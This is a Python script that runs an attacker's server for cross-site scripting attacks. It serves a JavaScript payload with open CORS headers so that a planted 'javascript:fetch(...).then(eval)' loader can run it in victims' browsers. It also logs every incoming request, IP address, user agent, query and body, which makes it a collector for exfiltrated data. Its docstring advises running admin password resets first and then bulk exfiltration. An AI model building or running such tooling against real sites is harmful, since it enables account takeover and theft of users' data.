#!/usr/bin/env python3
"""CORS payload server for javascript:-loader XSS.

Serves the hosted payload at /p with Access-Control-Allow-Origin: * so a planted
loader like `javascript:fetch('//HOST:PORT/p').then(r=>r.text()).then(eval)` can
read and eval it from any origin. Every other path returns a 1x1 GIF and all
requests are logged (method, path, client IP, UA, query, body).

Usage:
    python3 xss_payload_server.py --port 8083 --payload payload.js --log hits.log

Write the payload file yourself; keep it to the high-value admin action first
(password reset / lock clear), then bulk exfil.
"""

import argparse
import datetime
import http.server
import socketserver
import urllib.parse

GIF = (b'GIF89a\x01\x00\x01\x00\x80\x00\x00\x00\x00\x00\xff\xff\xff!\xf9\x04\x01\x00\x00\x00\x00,'
       b'\x00\x00\x00\x00\x01\x00\x01\x00\x00\x02\x02D\x01\x00;')

ARGS = None


class Handler(http.server.BaseHTTPRequestHandler):
    def _handle(self):
        q = urllib.parse.urlparse(self.path)
        body = ''
        n = int(self.headers.get('Content-Length') or 0)
        if n:
            try:
                body = self.rfile.read(min(n, 200000)).decode('utf-8', 'ignore')
            except Exception:
                body = ''
        rec = '%s %s %s %s Q=%s BODY=%s\n' % (
            datetime.datetime.now(), self.client_address[0], q.path,
            self.headers.get('User-Agent', '')[:80], q.query[:3000], body[:100000])
        with open(ARGS.log, 'a', encoding='utf-8') as f:
            f.write(rec)
        if q.path == '/p':
            try:
                data = open(ARGS.payload, 'rb').read()
            except Exception:
                data = b'/* missing payload */'
            self.send_response(200)
            self.send_header('Access-Control-Allow-Origin', '*')
            self.send_header('Access-Control-Allow-Headers', '*')
            self.send_header('Content-Type', 'application/javascript; charset=utf-8')
            self.send_header('Content-Length', str(len(data)))
            self.end_headers()
            self.wfile.write(data)
            return
        self.send_response(200)
        self.send_header('Access-Control-Allow-Origin', '*')
        self.send_header('Content-Type', 'image/gif')
        self.send_header('Content-Length', str(len(GIF)))
        self.end_headers()
        self.wfile.write(GIF)

    do_GET = _handle
    do_POST = _handle
    do_OPTIONS = _handle

    def log_message(self, *a):
        pass


def main():
    global ARGS
    ap = argparse.ArgumentParser()
    ap.add_argument('--port', type=int, default=8083)
    ap.add_argument('--payload', default='payload.js')
    ap.add_argument('--log', default='hits.log')
    ap.add_argument('--bind', default='0.0.0.0')
    ARGS = ap.parse_args()
    socketserver.TCPServer.allow_reuse_address = True
    with socketserver.TCPServer((ARGS.bind, ARGS.port), Handler) as httpd:
        print('serving /p from %s on %s:%d' % (ARGS.payload, ARGS.bind, ARGS.port), flush=True)
        httpd.serve_forever()


if __name__ == '__main__':
    main()
